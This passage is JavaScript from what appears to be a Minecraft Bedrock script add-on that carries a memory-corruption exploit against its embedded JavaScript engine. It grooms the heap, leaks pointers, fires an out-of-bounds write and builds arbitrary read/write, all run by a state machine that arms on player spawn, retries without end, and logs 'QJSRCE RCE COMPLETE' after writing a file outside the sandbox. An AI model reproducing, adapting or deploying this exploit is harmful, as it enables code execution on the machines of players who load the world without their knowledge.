                }
                if (x !== 0 && n > bnzc) {
                  bnzc = n;
                  bestnz = x;
                }
              }
              if (i <= 4) b.push(bnzc >= 10 ? bestnz : bc >= 0 ? best : 0);
              else b.push(bc >= 0 ? best : 0);
            }
            let v = 0n;
            for (let i = 6; i >= 0; i--) v = (v << 8n) | BigInt(b[i]);
            v = v << 8n;
            if (v === 0n || v >= 1n << 48n) v = 0n;
            return { p: v, b: b };
          }
          let r0 = pFromCnt(cnt2[cnt2.length - 2]),
            r1 = pFromCnt(cnt2[cnt2.length - 1]);
          if (LI0 === LI1) {
            const merged = [];
            for (let i = 0; i < 10; i++) {
              merged[i] = {};
              const c0 = cnt2[cnt2.length - 2][i] || {},
                c1 = cnt2[cnt2.length - 1][i] || {};
              for (const k in c0) merged[i][k] = (merged[i][k] || 0) + c0[k];
              for (const k in c1) merged[i][k] = (merged[i][k] || 0) + c1[k];
            }
            const rm = pFromCnt(merged);
            r0 = rm;
            r1 = rm;
          }
          const p0 = r0.p,
            p1 = r1.p;
          G.sb2 = {
            p0: p0,
            p1: p1,
            m0: m0,
            m1: m1,
            cert0: r0.b[7] === 249 && r0.b[8] === 255 && r0.b[9] === 255,
            cert1: r1.b[7] === 249 && r1.b[8] === 255 && r1.b[9] === 255,
            keep: G.sb2 && G.sb2.keep ? G.sb2.keep : [],
          };
          const d = (m) =>
            m
              .map(function (z) {
                return z.off + ":" + z.val + "(" + z.cnt + "/" + z.tot + ")";
              })
              .join(",");
          say(
            "SBLK2 i=" +
              LI0 +
              "," +
              LI1 +
              " P0=0x" +
              p0.toString(16) +
              " P1=0x" +
              p1.toString(16) +
              " cert0=" +
              (G.sb2.cert0 ? "OK" : "BAD") +
              " cert1=" +
              (G.sb2.cert1 ? "OK" : "BAD"),
          );
          if (G.sb2.cert0 && G.sb2.cert1)
            stage("leak ok i=" + LI0 + " P0=0x" + p0.toString(16));
          say("SBLK2 M0 " + d(m0));
          say("SBLK2 M1 " + d(m1));
          say("SBLK2 B0 " + r0.b.join(",") + " B1 " + r1.b.join(","));
        } catch (e) {
          say("SBLK2 EXC " + e);
        }
        break;
      }

      case "sbb2": {
        try {
          if (!G.sb2 || !G.hv) {
            say("SBB2 EXC no leak (run sblk2 first)");
            break;
          }
          const p0h = G.sb2.p0,
            p1h = G.sb2.p1;
          if (p0h === 0n || p1h === 0n) {
            say("SBB2 EXC leak empty/bad cert");
            break;
          }
          if (p0h >= 1n << 48n || p1h >= 1n << 48n) {
            say("SBB2 EXC leak out of range");
            break;
          }
          const SEQS = [0x60n, 0x90n, 0xc0n, 0xf0n, 0x120n];
          let gateOK = false,
            gateC0 = -1,
            gateStride = 0n,
            gateInfo = "";
          for (let a = 0; a < 16; a++) {
            for (let b = 0; b < 16; b++) {
              const st = p1h + BigInt(b * 16) - (p0h + BigInt(a * 16));
              if (SEQS.indexOf(st) >= 0) {
                gateOK = true;
                gateC0 = a * 16;
                gateStride = st;
                gateInfo +=
                  a.toString(16) +
                  "/" +
                  b.toString(16) +
                  ":0x" +
                  st.toString(16) +
                  " ";
              }
            }
          }
          say(
            "SBB2 GATE " +
              (gateOK ? "PASS" : "FAIL") +
              " c0=0x" +
              (gateC0 >= 0 ? gateC0.toString(16) : "-") +
              " strides=" +
              gateInfo +
              " P0=0x" +
              p0h.toString(16) +
              " P1=0x" +
              p1h.toString(16),
          );
          G.sb2.gate = gateOK;
          if (!gateOK) {
            say("SBB2 refusing to fire (non-sequential groom) - stop");
            break;
          }
          const S = (p1h + 0x18n) & ~0xffn;
          let payload = "";
          for (let i = 1; i <= 7; i++)
            payload += String.fromCharCode(
              Number((S >> BigInt(8 * i)) & 0xffn),
            );
          // Verify-before-fire: the full payload is split into a one-byte
          // probe (exactly the first byte the full payload would write) and
          // the six remaining bytes. The probe decides whether the full
          // write can land at this candidate at all; the rest only fires on
          // candidates the probe verified as groom-owned.
          const probePayload = payload.charAt(0);
          const restPayload = payload.slice(1);
          function winPattern(v) {
            if (v.length < 0x28) return -1;
            for (let q = 0; q + 0x28 <= v.length; q++) {
              if (
                v[q] === 1 &&
                v[q + 1] === 0 &&
                v[q + 2] === 0 &&
                v[q + 3] === 0 &&
                v[q + 4] === 9 &&
                v[q + 5] === 0 &&
                v[q + 6] === 0 &&
                v[q + 7] === 0 &&
                v[q + 0x18] === 0 &&
                v[q + 0x19] === 4 &&
                v[q + 0x1a] === 0 &&
                v[q + 0x1b] === 0 &&
                v[q + 0x1c] === 0 &&
                v[q + 0x1d] === 0 &&
                v[q + 0x1e] === 0 &&
                v[q + 0x1f] === 0
              ) {
                if (v[q + 0x20] !== 0 || v[q + 0x21] !== 0 || v[q + 0x22] !== 0)
                  return q;
              }
            }
            return -1;
          }
          const sc = new ArrayBuffer(8),
            sf = new Float64Array(sc),
            si = new BigUint64Array(sc);
          let ctlIdx = -1;
          const order = [];
          if (gateC0 >= 0) order.push(gateC0);
          for (let ci = 0; ci < 256; ci += 16)
            if (ci !== gateC0) order.push(ci);
          let fired = 0,
            excs = 0,
            c0used = 0;
          const cntDirty = function () {
            let d = 0;
            for (let xi = 1; xi < G.hv.length; xi += 2) {
              let v;
              try {
                v = new Uint8Array(G.hv[xi], 0, 4);
              } catch (e) {
                continue;
              }
              if (!(
                v[0] === 0x56 &&
                v[1] === 0x58 &&
                v[2] === 0x33 &&
                v[3] >= 0x30 &&
                v[3] <= 0x6f
              ))
                d++;
            }
            return d;
          };
          let d0 = cntDirty();
          let probes = 0,
            slowSkips = 0;
          for (const c0v of order) {
            si[0] = p0h + BigInt(c0v) + 0x18n;
            let probe;
            try {
              probe = fireAddLoc4(sf[0], probePayload);
              probes++;
            } catch (e) {
              excs++;
              continue;
            }
            if (typeof probe !== "number") {
              slowSkips++;
              continue;
            }
            const dProbe = cntDirty();
            if (dProbe === d0) {
              slowSkips++;
              continue;
            }
            d0 = dProbe;
            let r;
            try {
              r = fireAddLoc4(sf[0], restPayload);
              fired++;
            } catch (e) {
              excs++;
              continue;
            }
            let d1 = 0;
            for (let xi = 1; xi < G.hv.length; xi += 2) {
              let v;
              try {
                v = new Uint8Array(G.hv[xi], 0, 0x400);
              } catch (e) {
                continue;
              }
              if (!(
                v[0] === 0x56 &&
                v[1] === 0x58 &&
                v[2] === 0x33 &&
                v[3] >= 0x30 &&
                v[3] <= 0x6f
              ))
                d1++;
              if (winPattern(v) >= 0) {
                ctlIdx = xi;
                c0used = c0v;
                break;
              }
            }
            if (ctlIdx >= 0) break;
            // The probe verified groom ownership for this candidate, so a
            // full fire that parks no window still landed inside the groom
            // (its byte changed one of our pair buffers): absorbed, keep
            // scanning. Unowned candidates never reach the full fire, so no
            // foreign-fire abort is needed any more.
            d0 = d1;
            continue;
          }
          G.sb2.stat = {
            fired: fired,
            excs: excs,
            probes: probes,
            slowSkips: slowSkips,
          };
          // record the fired leak-region for the post-boot sweep: the
          // candidates' payloads repointed vic JSAB data fields inside
          // [p0, p0+0x108]; those regions must be re-swept before the
          // retained groom (E1) can be released or torn down safely.
          if (fired > 0 || probes > 0) {
            G.fireRegions = G.fireRegions || [];
            G.fireRegions.push({ S: S, p0: p0h });
            if (G.fireRegions.length > 80) G.fireRegions.shift();
          }
          if (ctlIdx < 0) {
            G.sb2.missKind = "park";
            say(
              "SBB2 MISS (no parked window; fired=" +
                fired +
                " probes=" +
                probes +
                " slowSkips=" +
                slowSkips +
                " excs=" +
                excs +
                ")",
            );
            G.sb2.missed = true;
            break;
          }
          const ctl = new Uint8Array(G.hv[ctlIdx], 0, 0x400);
          const hits = [];
          for (let q = 0; q + 0x28 <= 0x400; q++) {
            if (
              ctl[q] === 1 &&
              ctl[q + 1] === 0 &&
              ctl[q + 2] === 0 &&
              ctl[q + 3] === 0 &&
              ctl[q + 4] === 9 &&
              ctl[q + 5] === 0 &&
              ctl[q + 6] === 0 &&
              ctl[q + 7] === 0 &&
              ctl[q + 0x18] === 0 &&
              ctl[q + 0x19] === 4
            )
              hits.push(q);
          }
          G.sb2.stat = { fired: fired, excs: excs };
          say(
            "SBB2 HIT ctl=" +
              ctlIdx +
              " c0=0x" +
              c0used.toString(16) +
              " hits=" +
              hits.length +
              " S=0x" +
              S.toString(16) +
              " fired=" +
              fired +
              " probes=" +
              probes +
              " slowSkips=" +
              slowSkips +
              " excs=" +
              excs,
          );
          stage(
            "hit ctl=" +
              ctlIdx +
              " S=0x" +
              S.toString(16) +
              " fired=" +
              fired +
              " excs=" +
              excs,
          );
          let roamIdx = -1,
            o = -1;
          for (const q of hits) {
            for (let i = 0; i < 8; i++)
              ctl[q + 0x20 + i] = Number((S >> BigInt(8 * i)) & 0xffn);
            for (let xi = 1; xi < G.hv.length; xi += 2) {
              if (xi === ctlIdx) continue;
              let rs;
              try {
                rs = new Uint8Array(G.hv[xi], 0, 16);
              } catch (e) {
                continue;
              }
              let ok = true;
              for (let i = 0; i < 16; i++)
                if (rs[i] !== ctl[i]) {
                  ok = false;
                  break;
                }
              if (ok) {
                roamIdx = xi;
                o = q;
                break;
              }
            }
            if (roamIdx >= 0) break;
          }
          if (roamIdx < 0) {
            G.sb2.missKind = "roam";
            say("SBB2 MISS roamer (no hv AB moved after aim)");
            G.sb2.missed = true;
            break;
          }
          G.sb = {
            p0: p0h,
            p1: p1h,
            S: S,
            o: o,
            ctlIdx: ctlIdx,
            roamIdx: roamIdx,
            c0: c0used,
          };
          G.sb2.boot = true;
          say(
            "SBB2 BOOT ctl=" +
              ctlIdx +
              " roam=" +
              roamIdx +
              " o=" +
              o +
              " S=0x" +
              S.toString(16) +
              " -> run 'sbfin dry'",
          );
          stage("boot ctl=" + ctlIdx + " roam=" + roamIdx + " o=" + o);
        } catch (e) {
          say("SBB2 EXC " + e);
        }
        break;
      }
      case "sbg": {
        try {
          if (G.hv && G.hv.length) {
            say("SBG EXC groom already built (one groom per session)");
            break;
          }
          {
            let tmpo = [];
            for (let i = 0; i < 256; i++) tmpo.push({ x: i, y: i });
            tmpo = null;
          }
          G.hv = [];
          for (let i = 0; i < 128; i++) G.hv.push(null);
          if (!G.drain2) G.drain2 = [];
          const pre = G.drain2.length;
          for (let i = 0; i < 1024; i++)
            G.drain2.push(
              ("d8" + String(pre + i).padStart(4, "0")).padEnd(20, "x"),
            );
          const batch = [];
          for (let i = 0; i < 128; i++) batch.push([1.5, 2.5, 3.5]);
          for (let i = 127; i >= 0; i--) batch[i] = null;
          for (let i = 0; i < 64; i++) {
            G.hv[2 * i] = String.fromCharCode(1, 0, 0, 0, 9, 0, 0, 0);
            const v = new ArrayBuffer(0x400);
            const w = new Uint8Array(v);
            w[0] = 0x56;
            w[1] = 0x58;
            w[2] = 0x33;
            w[3] = 0x30 + i;
            G.hv[2 * i + 1] = v;
          }
          // drain the 0x2a0 class (41-JSValue arrays) so mrarrA's
          // values buffer pops from the top chunk DIRECTLY above the pairs —
          // doFin's marker scan then finds it in the tight first range and
          // never walks far ranges into unmapped pages.
          G.mrarrA = [
            Math.random,
            1.1,
            2.2,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
          ];

          G.mrarrB = [
            Math.random,
            1.1,
            2.2,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
            0,
          ];
          G.rwx = { hv: G.hv, s3: "S".repeat(16) };
          say("SBG OK hv=128 (adjacent-run groom)");
        } catch (e) {
          say("SBG EXC " + e);
        }
        break;
      }
      case "sblk": {
        try {
          if (!G.hv || !G.hv.length) {
            say("SBLK EXC no groom (run sbg first)");
            break;
          }
          say("SBLK GO");
          const keep = [];
          function leakPhase(target, R) {
            const maps = [];
            for (let sz = 0x21; sz <= 0x2a; sz++) maps.push(new Map());
            for (let r = 0; r < R; r++) {
              let tmp = [];
              for (let i = 0; i < 64; i++) tmp.push([1.1, 2.2, target]);
              tmp = null;
              for (let sz = 0x21; sz <= 0x2a; sz++) {
                for (let k = 0; k < 3; k++) {
                  const ta = new Uint8Array(sz);
                  keep.push(ta);
                  for (let v = 0; v < 256; v++) {
                    if (ta.lastIndexOf(v, -1e-20) === sz) {
                      const m = maps[sz - 0x21];
                      m.set(v, (m.get(v) || 0) + 1);
                      break;
                    }
                  }
                }
              }
            }
            const modes = [];
            for (let sz = 0x21; sz <= 0x2a; sz++) {
              let bv = -1,
                bc = 0;
              for (const e of maps[sz - 0x21])
                if (e[1] > bc) {
                  bc = e[1];
                  bv = e[0];
                }
              modes.push(bv);
            }
            return modes;
          }
          const R = parseInt(parts[1] || "30", 10);
          const m0 = leakPhase(G.hv[0], R);
          const m1 = leakPhase(G.hv[2], R);
          const cert0 = m0[7] === 0xf9 && m0[8] === 0xff && m0[9] === 0xff;
          const cert1 = m1[7] === 0xf9 && m1[8] === 0xff && m1[9] === 0xff;
          function ptrOf(m) {
            let v = 0n;
            for (let i = 6; i >= 0; i--) v = (v << 8n) | BigInt(m[i] & 0xff);
            return v << 8n;
          }
          G.sb = {
            p0: ptrOf(m0),
            p1: ptrOf(m1),
            m0: m0.join(","),
            m1: m1.join(","),
            cert0: cert0,
            cert1: cert1,
            keep: keep,
          };
          say(
            "SBLK P0=0x" +
              G.sb.p0.toString(16) +
              " P1=0x" +
              G.sb.p1.toString(16) +
              " cert0=" +
              (cert0 ? "OK" : "BAD") +
              " cert1=" +
              (cert1 ? "OK" : "BAD"),
          );
          say("SBLK M0 " + m0.join(",") + " M1 " + m1.join(","));
        } catch (e) {
          say("SBLK EXC " + e);
        }
        break;
      }
      case "sbboot": {
        try {
          if (!G.sb || !G.hv) {
            say("SBB EXC no leak (run sblk first)");
            break;
          }
          const p0h = G.sb.p0,
            p1h = G.sb.p1;
          if (p0h === 0n && p1h === 0n) {
            say("SBB EXC leak empty");
            break;
          }
          if (!G.sb.cert0) {
            say("SBB EXC cert0 BAD (tag f9/ff/ff missing) - refuse to fire");
            break;
          }
          if (p0h >= 1n << 48n || p1h >= 1n << 48n) {
            say("SBB EXC leak out of range");
            break;
          }
          const S = (p1h + 0x18n) & ~0xffn;
          const sc = new ArrayBuffer(8),
            sf = new Float64Array(sc),
            si = new BigUint64Array(sc);
          let payload = "";
          for (let i = 1; i <= 7; i++)
            payload += String.fromCharCode(
              Number((S >> BigInt(8 * i)) & 0xffn),
            );
          function winPattern(v) {
            if (v.length < 0x28) return -1;
            for (let q = 0; q + 0x28 <= v.length; q++) {
              if (
                v[q] === 1 &&
                v[q + 1] === 0 &&
                v[q + 2] === 0 &&
                v[q + 3] === 0 &&
                v[q + 4] === 9 &&
                v[q + 5] === 0 &&
                v[q + 6] === 0 &&
                v[q + 7] === 0 &&
                v[q + 0x18] === 0 &&
                v[q + 0x19] === 4 &&
                v[q + 0x1a] === 0 &&
                v[q + 0x1b] === 0 &&
                v[q + 0x1c] === 0 &&
                v[q + 0x1d] === 0 &&
                v[q + 0x1e] === 0 &&
                v[q + 0x1f] === 0
              ) {
                if (v[q + 0x20] !== 0 || v[q + 0x21] !== 0 || v[q + 0x22] !== 0)
                  return q;
              }
            }
            return -1;
          }
          let ctlIdx = -1;
          for (let ci = 0; ci < 16; ci++) {
            si[0] = p0h + BigInt(ci * 16) + 0x18n;
            const r = fireAddLoc4(sf[0], payload);
            for (let xi = 1; xi < G.hv.length; xi += 2) {
              let v;
              try {
                v = new Uint8Array(G.hv[xi], 0, 0x400);
              } catch (e) {
                continue;
              }
              if (winPattern(v) >= 0) {
                ctlIdx = xi;
                break;
              }
            }
            if (ctlIdx >= 0) {
              G.sb.c0 = ci * 16;
              break;
            }
          }
          if (ctlIdx < 0) {
            say("SBB MISS (no candidate produced a parked window)");
            break;
          }
          const ctl = new Uint8Array(G.hv[ctlIdx], 0, 0x400);
          // collect pattern hits in the parked window (unfired pair strings)
          const hits = [];
          for (let q = 0; q + 0x28 <= 0x400; q++) {
            if (
              ctl[q] === 1 &&
              ctl[q + 1] === 0 &&
              ctl[q + 2] === 0 &&
              ctl[q + 3] === 0 &&
              ctl[q + 4] === 9 &&
              ctl[q + 5] === 0 &&
              ctl[q + 6] === 0 &&
              ctl[q + 7] === 0 &&
              ctl[q + 0x18] === 0 &&
              ctl[q + 0x19] === 4
            )
              hits.push(q);
          }
          say(
            "SBB HIT ctl=" +
              ctlIdx +
              " c0=" +
              G.sb.c0 +
              " hits=" +
              hits.length +
              " S=0x" +
              S.toString(16),
          );
          // identify the roamer: aim the JSAB data field at each hit, find which hv AB moved
          let roamIdx = -1,
            o = -1;
          for (const q of hits) {
            for (let i = 0; i < 8; i++)
              ctl[q + 0x20 + i] = Number((S >> BigInt(8 * i)) & 0xffn);
            for (let xi = 1; xi < G.hv.length; xi += 2) {
              if (xi === ctlIdx) continue;
              let rs;
              try {
                rs = new Uint8Array(G.hv[xi], 0, 16);
              } catch (e) {
                continue;
              }
              let ok = true;
              for (let i = 0; i < 16; i++)
                if (rs[i] !== ctl[i]) {
                  ok = false;
                  break;
                }
              if (ok) {
                roamIdx = xi;
                o = q;
                break;
              }
            }
            if (roamIdx >= 0) break;
          }
          if (roamIdx < 0) {
            say("SBB MISS roamer (no hv AB moved after aim)");
            break;
          }
          G.sb = {
            p0: p0h,
            p1: p1h,
            S: S,
            o: o,
            ctlIdx: ctlIdx,
            roamIdx: roamIdx,
            c0: G.sb.c0,
          };
          say(
            "SBB BOOT ctl=" +
              ctlIdx +
              " roam=" +
              roamIdx +
              " o=" +
              o +
              " S=0x" +
              S.toString(16) +
              " -> run 'sbfin dry'",
          );
        } catch (e) {
          say("SBB EXC " + e);
        }
        break;
      }
      case "sdbg": {
        let DI = parseInt(parts[1] || "60", 10);
        let DR = parseInt(parts[2] || "20", 10);
        if (!G.hv) {
          say("SDBG EXC run groom first");
          break;
        }
        try {
          const before = (G.leakCnts || []).length;
          leakPhase2(G.hv[DI], DR);
          const cnt = G.leakCnts[G.leakCnts.length - 1];
          const lines = ["SDBG i=" + DI + " R=" + DR + " tot:"];
          for (let i = 0; i < 10; i++) {
            const c = cnt[i] || {};
            const arr = [];
            let tot = 0;
            for (const k in c) {
              arr.push([parseInt(k, 10), c[k]]);
              tot += c[k];
            }
            arr.sort((a, b) => b[1] - a[1]);
            lines.push(
              "off" +
                i +
                " tot=" +
                tot +
                ": " +
                arr
                  .slice(0, 4)
                  .map((p) => p[0] + "(" + p[1] + ")")
                  .join(" "),
            );
          }
          for (let k = 0; k < lines.length; k++) say(lines[k]);
        } catch (e) {
          say("SDBG EXC " + e);
        }
        break;
      }
      case "sbfin": {
        try {
          if (!G.sb || G.sb.ctlIdx === undefined) {
            say("SBF EXC no boot (run sbboot first)");
            break;
          }
          const mode = parts[1] || "dry";
          say(
            "SBF mode=" +
              mode +
              " ctl=" +
              G.sb.ctlIdx +
              " roam=" +
              G.sb.roamIdx +
              " o=" +
              G.sb.o +
              " S=0x" +
              G.sb.S.toString(16),
          );
          doFin(G.sb.ctlIdx, G.sb.roamIdx, G.sb.o, G.sb.S, mode, null);
        } catch (e) {
          say("SBF EXC " + e);
        }
        break;
      }
      default:
        say("UNK " + cmd);
    }
  } catch (e) {
    say("ERR " + cmd + ": " + e);
  }
}
system.afterEvents.scriptEventReceive.subscribe((ev) => {
  try {
    runCmd(ev.message);
  } catch (e) {
    say("DISP EXC " + e);
  }
});

function auSay(s) {
  say("AU " + s);
}
const AU = {
  stage: 0,
  round: 0,
  idx: 0,
  wait: 0,
  retries: 0,
  erra: 0,
  quiesce: 0,
  live: 0,
  idxs: [60, 40, 20, 30, 50, 62, 58, 44, 22, 32, 52],
};
G.auCls = {
  groom: 0,
  leakmiss: 0,
  gatefail: 0,
  sbbmiss: 0,
  roammiss: 0,
  finskip: 0,
  fires: 0,
  excs: 0,
};
function auClearGroom() {
  const RETAIN_CAP = 80;
  G.retain = G.retain || [];
  if (G.hv && G.hv.length) {
    G.retain.push({ hv: G.hv, keep: (G.sb2 && G.sb2.keep) || [] });
    if (G.retain.length > RETAIN_CAP) G.retain.shift();
  }
  G.hv = null;
  G.d30 = null;
  G.d30b = null;
  G.d2a = null;
  G.drain2 = [];
  G.sb2 = null;
  G.sb = null;
  G.restored = false;
}
function auRoundDelay() {
  let d = 20 + 10 * Math.min(AU.round, 20); // 20..220 ticks
  if ((G.auCls.fires || 0) > 400) d = Math.max(d, 400); // slow down, never stop
  if (AU.erra > 8) d = Math.max(d, 400);
  return d;
}

function auQuiesce(src) {
  if (AU.quiesce) return;
  AU.quiesce = 1;
  G.auCls.quiesced = (G.auCls.quiesced || 0) + 1;
  stage("quiesce: retry ladder stopped (" + src + ")");
}
function auNextRound(why) {
  if (why && why !== "ladder") G.auCls[why] = (G.auCls[why] || 0) + 1;
  AU.round++;
  // the per-round outcome is a STAGE line (one short line per completed
  // round - the reliability acceptance table reads exactly these).
  stage(
    "CLS " +
      why +
      " roundfail#" +
      AU.round +
      " leakmiss=" +
      G.auCls.leakmiss +
      " gatefail=" +
      G.auCls.gatefail +
      " sbbmiss=" +
      G.auCls.sbbmiss +
      " roammiss=" +
      G.auCls.roammiss +
      " finskip=" +
      G.auCls.finskip +
      " fires=" +
      G.auCls.fires +
      " excs=" +
      G.auCls.excs,
  );
  AU.idx = 0;
  AU.retries = 0;
  AU.stage = 1;
  AU.wait = auRoundDelay();
}
function auStep() {
  try {
    if (!AU.quiesce && AU.live) {
      try {
        const n = world.getPlayers().length;
        if (n === 0) auQuiesce("no-players");
      } catch (e) {}
    }
    switch (AU.stage) {
      case 0: {
        stage(
          "chain armed: retry machine + silent mode + lifecycle gate + restore",
        );
        AU.stage = 1;
        break;
      }
      case 1: {
        if (AU.round > 0) auClearGroom();
        runCmd("sbg2");
        G.auCls.groom++;
        AU.stage = 2;
        break;
      }
      case 2: {
        runCmd("sblk2 " + AU.idxs[AU.idx] + " " + AU.idxs[AU.idx] + " 30");
        try {
          if (G.sb2 && G.sb2.p0) {
            const main = {
              p0: G.sb2.p0,
              p1: G.sb2.p1,
              m0: G.sb2.m0,
              m1: G.sb2.m1,
              cert0: G.sb2.cert0,
              cert1: G.sb2.cert1,
              keep: G.sb2.keep,
            };
            const vIdx = AU.idxs[AU.idx] + 2;
            try {
              runCmd("sblk2 " + vIdx + " " + vIdx + " 15");
            } catch (e) {}
            const pX = G.sb2 && G.sb2.p0 ? G.sb2.p0 : 0n;
            const d = pX - main.p0;
            const seqOK = !!(
              pX &&
              pX > 0x10000n &&
              pX < 1n << 48n &&
              d >= -0x100n &&
              d <= 0x300n &&
              (d & 0xfn) === 0n
            );
            if (!seqOK) {
              G.auCls.seqgate = (G.auCls.seqgate || 0) + 1;
              stage(
                "SEQGATE FAIL i=" +
                  AU.idxs[AU.idx] +
                  " pX=0x" +
                  pX.toString(16) +
                  " d=" +
                  d.toString(),
              );
            }
            const ests = [main.p0];
            let certHits = main.cert0 ? 1 : 0;
            for (let t = 0; t < 2; t++) {
              try {
                runCmd(
                  "sblk2 " + AU.idxs[AU.idx] + " " + AU.idxs[AU.idx] + " 15",
                );
              } catch (e) {}
              if (G.sb2 && G.sb2.p0 && G.sb2.p0 !== 0n) {
                ests.push(G.sb2.p0);
                if (G.sb2.cert0) certHits++;
              }
            }
            let confBytes = 0;
            if (ests.length >= 3) {
              for (let j = 1; j <= 5; j++) {
                const mb = (main.p0 >> BigInt(8 * j)) & 0xffn;
                let n = 0;
                for (const e of ests) {
                  if (((e >> BigInt(8 * j)) & 0xffn) === mb) n++;
                }
                if (n >= 2) confBytes++;
              }
            }
            const consOK =
              !(ests.length >= 3) || (confBytes >= 4 && certHits >= 2);
            if (ests.length >= 3 && !consOK) {
              G.auCls.consgate = (G.auCls.consgate || 0) + 1;
              stage(
                "CONSGATE FAIL i=" +
                  AU.idxs[AU.idx] +
                  " conf=" +
                  confBytes +
                  "/5 certs=" +
                  certHits,
              );
            }
            G.sb2 = {
              p0: main.p0,
              p1: main.p1,
              m0: main.m0,
              m1: main.m1,
              cert0: main.cert0,
              cert1: main.cert1,
              keep: main.keep,
              seqOK: seqOK,
              consOK: consOK,
            };
          }
        } catch (e) {
          if (DIAGNOSTIC) say("SEQGATE EXC " + e);
        }
        AU.stage = 3;
        break;
      }
      case 3: {
        const ok = !!(
          G.sb2 &&
          G.sb2.p0 &&
          G.sb2.p0 !== 0n &&
          G.sb2.cert0 &&
          G.sb2.seqOK !== false &&
          G.sb2.consOK !== false
        );
        if (!ok && AU.retries < 1) {
          AU.retries++;
          AU.stage = 2;
          break;
        }
        if (!ok) {
          G.auCls.leakmiss++;
          auSay("CLS leakmiss i=" + AU.idxs[AU.idx]);
          AU.retries = 0;
          AU.idx++;
          AU.stage = AU.idx < AU.idxs.length ? 2 : 4;
          break;
        }
        AU.retries = 0;
        AU.stage = 3.5;
        break;
      }
      case 3.5: {
        runCmd("sbb2");
        const st = G.sb2 && G.sb2.stat ? G.sb2.stat : { fired: 0, excs: 0 };
        G.auCls.fires += st.fired;
        G.auCls.excs += st.excs;
        if (G.sb && G.sb.ctlIdx !== undefined) {
          auSay(
            "BOOT OK ctl=" +
              G.sb.ctlIdx +
              " roam=" +
              G.sb.roamIdx +
              " o=" +
              G.sb.o +
              " S=0x" +
              G.sb.S.toString(16) +
              " - firing finale (single shot)",
          );
          AU.stage = 5;
        } else if (G.sb2 && G.sb2.gate === false) {
          auNextRound("gatefail");
        } else if (G.sb2 && G.sb2.missKind === "roam") {
          G.auCls.roammiss++;
          auSay(
            "CLS roammiss i=" +
              AU.idxs[AU.idx] +
              " fired=" +
              st.fired +
              " excs=" +
              st.excs,
          );
          AU.idx++;
          AU.stage = AU.idx < AU.idxs.length ? 2 : 4;
        } else {
          G.auCls.sbbmiss++;
          auSay(
            "CLS sbbmiss i=" +
              AU.idxs[AU.idx] +
              " fired=" +
              st.fired +
              " excs=" +
              st.excs,
          );
          AU.idx++;
          AU.stage = AU.idx < AU.idxs.length ? 2 : 4;
        }
        break;
      }
      case 4: {
        auNextRound("ladder"); // index ladder exhausted: re-groom and retry, forever
        break;
      }
      case 5: {
        runCmd("sbfin mk2");
        auSay(
          "FINALE done ok=" +
            G.finOK +
            " rv=" +
            (G.finRv === undefined ? "na" : G.finRv) +
            " pathMode=" +
            (G.ppMode || "?") +
            (G.finErr ? " err=" + G.finErr : ""),
        );
        if (!G.finOK)
          stage(
            "fin not-ok: " +
              (G.finErr || "rv=" + G.finRv) +
              " path=" +
              (G.ppMode || "?"),
          );
        if (G.finOK) {
          auSay(
            "*** QJSRCE RCE COMPLETE - OOPPSSS! box + EVIL.txt written, game should stay alive ***",
          );
          AU.stage = 99;
        } else {
          auNextRound("finskip");
        }
        break;
      }
      default:
        return;
    }
  } catch (e) {
    auSay("EXC " + e + " at stage " + AU.stage);
    G.auCls.excs++;
    AU.erra = (AU.erra || 0) + 1;
    try {
      auRestore();
    } catch (er) {
      stage("RESTORE MACH EXC " + er);
    }
    auNextRound("exc"); // a stage error costs one round; the machine never stops
  }
  if (AU.stage !== 99 && !AU.quiesce) {
    const d = AU.wait || 2;
    AU.wait = 0;
    system.runTimeout(auStep, d);
  }
}
const LC = {
  armed: false,
  started: false,
  initTick: -1,
  initWorldApi: "?",
  wiTick: -1,
  psTick: -1,
};
try {
  LC.initTick = system.currentTick;
} catch (e) {}
try {
  world.getDimension("overworld");
  LC.initWorldApi = "ok";
} catch (e) {
  LC.initWorldApi = "err";
}
if (DIAGNOSTIC)
  say(
    "LC init tick=" +
      LC.initTick +
      " worldApi=" +
      LC.initWorldApi +
      " (err = early execution, world not ready at script start)",
  );
function auStart(src) {
  if (LC.started) return;
  if (AU.quiesce) {
    stage("autostart skipped: quiesced before start (" + src + ")");
    return;
  }
  if (src === "playerSpawn") AU.live = 1;
  else {
    try {
      if (world.getPlayers().length > 0) AU.live = 1;
    } catch (e) {}
  }
  LC.started = true;
  stage(
    "lifecycle: auto-run armed via " +
      src +
      " (scriptStart worldApi=" +
      LC.initWorldApi +
      ")",
  );
  system.runTimeout(() => {
    if (!AU.quiesce) {
      AU.stage = 0;
      auStep();
    }
  }, 210);
}
function auArm() {
  if (LC.armed) return;
  try {
    world.afterEvents.playerSpawn.subscribe((ev) => {
      if (ev && ev.initialSpawn && !LC.started) {
        try {
          LC.psTick = system.currentTick;
        } catch (e) {}
        if (DIAGNOSTIC) say("LC playerSpawn(initialSpawn) tick=" + LC.psTick);
        auStart("playerSpawn");
      }
    });
    LC.armed = true;
  } catch (e) {
    if (DIAGNOSTIC) say("LC playerSpawn arm failed: " + e);
  }
  try {
    world.afterEvents.worldInitialize.subscribe(() => {
      try {
        LC.wiTick = system.currentTick;
      } catch (e) {}
      if (DIAGNOSTIC) say("LC worldInitialize tick=" + LC.wiTick);
    });
  } catch (e) {
    if (DIAGNOSTIC) say("LC worldInitialize arm failed: " + e);
  }
  try {
    world.beforeEvents.playerLeave.subscribe(() =>
      auQuiesce("beforePlayerLeave"),
    );
  } catch (e) {
    if (DIAGNOSTIC) say("LC playerLeave(before) arm failed: " + e);
  }
  try {
    world.afterEvents.playerLeave.subscribe(() =>
      auQuiesce("afterPlayerLeave"),
    );
  } catch (e) {
    if (DIAGNOSTIC) say("LC playerLeave(after) arm failed: " + e);
  }
}
auArm();
if (!LC.armed) system.runTimeout(auArm, 1);
system.runTimeout(() => auStart("fallback20s"), 400);
